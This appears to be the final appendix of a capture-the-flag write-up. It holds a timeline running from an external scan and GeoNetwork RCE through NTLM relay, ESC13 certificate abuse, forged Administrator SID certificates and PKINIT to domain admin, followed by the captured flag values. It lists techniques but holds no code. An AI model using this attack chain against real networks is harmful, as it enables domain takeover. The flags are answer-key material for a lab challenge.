## Appendix C — Timeline

| Time | Activity |
|---|---|
| 00:39 | External nmap: 22, 80, 443, 3000 |
| 00:52 | GeoNetwork formatter upload RCE |
| 01:02 | PostGIS VRT read of `/etc/airport-gis/notify.env` |
| 01:03 | Rocket.Chat enumeration with `gabby.t` |
| 01:43 | ADFS NTLM relay started |
| 01:52 | ADFS cookies captured from WKSTN01 |
| 02:02 | Isabel password takeover |
| 02:05 | ESC13 `GroupPolicy_Audit` certificate issued |
| 02:24 | Rubeus PKINIT → `GPO-Auditors` TGT |
| 02:44 | RDP to DC01 as Isabel |
| 03:03 | TameMyCerts policy directory discovered |
| 03:20 | First forged Administrator SID CSR |
| 04:08 | Successful TameMyCerts policy with SID 500 |
| 04:11 | Administrator PKINIT → TGT + NT hash |
| 04:11 | Root flag read from DC01 |

---

## Flags

| Flag | Host | Path |
|---|---|---|
| User | WKSTN01 | `C:\Users\Administrator\Desktop\user.txt` |
| Root | DC01 | `C:\Users\Administrator\Desktop\root.txt` |

```text
user.txt: 26dff5ee3ed9e5a9b35beda6f35106e0
root.txt: 259e6150dbfa1b9835abcd9486db53f9
```

---

*Write-up completed 16 November 2026.*
